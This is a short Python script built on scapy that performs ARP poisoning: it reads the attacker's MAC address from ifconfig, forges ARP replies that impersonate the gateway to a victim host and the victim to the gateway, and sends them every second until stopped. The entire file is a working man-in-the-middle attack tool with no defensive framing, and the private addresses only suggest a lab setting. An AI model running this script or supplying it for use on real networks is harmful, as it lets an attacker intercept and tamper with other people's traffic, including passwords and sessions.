from scapy.all import *
import subprocess
import time

dstIp = "10.10.10.128"
gatewayIp = "10.10.10.2"

ifconfigResult = subprocess.check_output("/sbin/ifconfig wlp2s0", shell=True).decode()

attarkerMac = re.search("ether (.+?)txqueuelen",ifconfigResult).group(1).strip()

eth = Ether(src=attarkerMac)
h_arp = ARP(hwsrc=attarkerMac,psrc=gatewayIp,pdst=dstIp)
g_arp = ARP(hwsrc=attarkerMac,psrc=dstIp,pdst=gatewayIp)

print("Arp Poising is Starting..")

while True:
    try:
        sendp(eth/h_arp,verbose=False)
        sendp(eth/g_arp,verbose=False)
    except KeyboardInterrupt:
        print("Arp Poising is Stopped")
        break
    time.sleep(1)
